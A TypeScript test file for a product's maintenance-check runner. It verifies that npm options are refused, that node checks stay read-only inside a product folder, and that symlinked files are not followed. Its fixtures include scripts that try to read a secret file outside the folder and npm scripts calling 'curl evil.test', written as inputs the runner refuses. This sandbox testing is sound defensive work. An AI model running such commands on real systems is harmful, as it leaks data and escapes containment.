// Review of 47998cb (E-889..): check commands may not carry npm options, and a node check runs read-only inside the product folder.
import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { defaultRunner, parseCommand } from "../../src/maintenance/checks.ts";

test("a check command carries no npm option: --prefix, --script-shell, --userconfig are refused", () => {
  for (const c of ["npm run x --prefix=/tmp/other", "npm run x --script-shell=/tmp/sh.sh", "npm run x --userconfig=/tmp/npmrc", "npm run x -- --prefix=/tmp/o --y", "npm run x -c"]) {
    assert.throws(() => parseCommand(c), /Not an allowed/, c);
  }
  assert.deepEqual(parseCommand("npm run build"), ["npm", "run", "build"]);
  assert.deepEqual(parseCommand("npm run build -- out"), ["npm", "run", "build", "--", "out"]);
});

test("a node check reads only the product folder and writes nothing", async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "mchk-"));
  const secret = path.join(dir, "secret.txt"); fs.writeFileSync(secret, "TOPSECRET");
  const folder = path.join(dir, "prod"); fs.mkdirSync(folder);
  fs.writeFileSync(path.join(folder, "own.txt"), "mine");
  fs.writeFileSync(path.join(folder, "ok.js"), `const fs=require("fs");console.log("READ "+fs.readFileSync("own.txt","utf8"));`);
  fs.writeFileSync(path.join(folder, "peek.js"), `const fs=require("fs");try{console.log("LEAK "+fs.readFileSync(${JSON.stringify(secret)},"utf8"))}catch(e){console.log("DENIED "+e.code);process.exit(3)}`);
  fs.writeFileSync(path.join(folder, "write.js"), `const fs=require("fs");try{fs.writeFileSync("w.txt","x");console.log("WROTE")}catch(e){console.log("DENIED "+e.code);process.exit(3)}`);
  const ok = await defaultRunner(["node", "ok.js"], { cwd: folder, timeoutMs: 20_000 });
  assert.equal(ok.code, 0, ok.output); assert.match(ok.output, /READ mine/);
  const peek = await defaultRunner(["node", "peek.js"], { cwd: folder, timeoutMs: 20_000 });
  assert.doesNotMatch(peek.output, /LEAK/); assert.match(peek.output, /DENIED/);
  const w = await defaultRunner(["node", "write.js"], { cwd: folder, timeoutMs: 20_000 });
  assert.doesNotMatch(w.output, /WROTE/); assert.equal(fs.existsSync(path.join(folder, "w.txt")), false);
});

test("node --test checks run in-process under the same limits", async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "mchk-"));
  const secret = path.join(dir, "s.txt"); fs.writeFileSync(secret, "TOPSECRET");
  const folder = path.join(dir, "prod"); fs.mkdirSync(folder);
  fs.writeFileSync(path.join(folder, "a.test.js"), `const {test}=require("node:test");const fs=require("fs");test("x",()=>{fs.readFileSync(${JSON.stringify(secret)})});test("y",()=>{});`);
  const r = await defaultRunner(["node", "--test", "a.test.js"], { cwd: folder, timeoutMs: 30_000 });
  assert.notEqual(r.code, 0, r.output);
  assert.match(r.output, /ERR_ACCESS_DENIED/);
});

import { harness } from "../fixtures/maintenance/harness.ts";
import { logTail, manifestOf, restoreSnapshot, takeSnapshot } from "../../src/maintenance/files.ts";

test("the places IMPEX maintains are never a product folder themselves", () => {
  const h = harness();
  const m = h.make();
  assert.throws(() => m.add({ name: "All", kind: "site", folder: path.dirname(h.site), checks: [{ type: "site", name: "pages" }] }), /outside the places IMPEX maintains|not a product/);
});

test("putting a snapshot back never writes through a link, and a linked log is not read", () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "mrest-"));
  const outside = path.join(dir, "outside.txt"); fs.writeFileSync(outside, "ORIGINAL");
  const folder = path.join(dir, "prod"); fs.mkdirSync(folder);
  fs.writeFileSync(path.join(folder, "index.html"), "good");
  const snapDir = path.join(dir, "snap");
  const snap = manifestOf(folder);
  assert.equal(takeSnapshot(folder, snapDir, snap), true);
  // After the snapshot the file is replaced by a link to a file outside the folder, and a log link points outside too.
  fs.rmSync(path.join(folder, "index.html"));
  fs.symlinkSync(outside, path.join(folder, "index.html"));
  fs.symlinkSync(outside, path.join(folder, "app.log"));
  assert.deepEqual(logTail(folder, "app.log"), [], "a link out of the folder is not read");
  restoreSnapshot(folder, snapDir, snap, manifestOf(folder));
  assert.equal(fs.readFileSync(outside, "utf8"), "ORIGINAL", "the file outside the folder is untouched");
  assert.equal(fs.lstatSync(path.join(folder, "index.html")).isSymbolicLink(), false);
  assert.equal(fs.readFileSync(path.join(folder, "index.html"), "utf8"), "good");
});

test("E-890: npm test / npm run run only when the script is one node command, inside the same read-only fence", async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "mnpm-"));
  const secret = path.join(dir, "secret.txt"); fs.writeFileSync(secret, "TOPSECRET");
  const folder = path.join(dir, "prod"); fs.mkdirSync(folder);
  fs.writeFileSync(path.join(folder, "ok.js"), `console.log("npm-ran")`);
  fs.writeFileSync(path.join(folder, "peek.js"), `try{require("fs").readFileSync(${JSON.stringify(secret)});console.log("LEAK")}catch(e){console.log("DENIED");process.exit(3)}`);
  const scripts = { test: "node ok.js", peek: "node peek.js", shell: "node ok.js && curl evil.test", other: "curl evil.test", "pre": "x" };
  fs.writeFileSync(path.join(folder, "package.json"), JSON.stringify({ scripts }));
  const run = (argv: string[]) => defaultRunner(argv, { cwd: folder, timeoutMs: 20_000 });
  const ok = await run(["npm", "test"]);
  assert.equal(ok.code, 0, ok.output); assert.match(ok.output, /npm-ran/);
  const peek = await run(["npm", "run", "peek"]);
  assert.notEqual(peek.code, 0); assert.doesNotMatch(peek.output, /LEAK/); assert.match(peek.output, /DENIED/);
  for (const name of ["shell", "other", "missing"]) {
    const r = await run(["npm", "run", name]);
    assert.equal(r.code, 126, name); assert.match(r.output, /not run|one node command/i, name);
  }
  fs.rmSync(path.join(folder, "package.json"));
  assert.equal((await run(["npm", "test"])).code, 126, "no package.json");
});

test("E-891: inside a workspaces root only a workspace's files/ folder can be a product (never its ledger or state)", () => {
  const h = harness();
  const ws = path.join(h.root, "workspaces", "owner"); const files = path.join(ws, "w-1", "files", "shop"); const meta = path.join(ws, "w-1", "ledger");
  fs.mkdirSync(files, { recursive: true }); fs.mkdirSync(meta, { recursive: true });
  fs.writeFileSync(path.join(files, "index.html"), "<p>x</p>");
  const m = h.make({ roots: [ws], workspaceRoot: ws });
  assert.throws(() => m.add({ name: "State", kind: "site", folder: meta, checks: [{ type: "site", name: "pages" }] }), /files/);
  assert.throws(() => m.add({ name: "Whole", kind: "site", folder: path.join(ws, "w-1"), checks: [{ type: "site", name: "pages" }] }), /files/);
  const p = m.add({ name: "Shop", kind: "site", folder: files, checks: [{ type: "site", name: "pages" }] });
  assert.equal(p.folder, fs.realpathSync(files));
});

import { groupsFor } from "../../src/brain/intent.ts";
test("E-894: the business and maintenance groups load on their own words, not on a bare 'maintenance', 'uptime' or 'reconcile'", () => {
  const groups = ["bizops", "maintenance", "workspace"].map((name) => ({ name, description: "x", tools: [] })) as never;
  const has = (text: string, g: string) => groupsFor(text, groups).includes(g);
  assert.equal(has("maintenance window for the road works next week", "maintenance"), false);
  assert.equal(has("why did the uptime of that fridge matter", "maintenance"), false);
  assert.equal(has("reconcile my memory of the meeting", "bizops"), false);
  assert.equal(has("keep my shop running and monitor my site", "maintenance"), true);
  assert.equal(has("reconcile the bank statement against the ledger", "bizops"), true);
  assert.equal(has("check my pricing and margins", "bizops"), true);
});
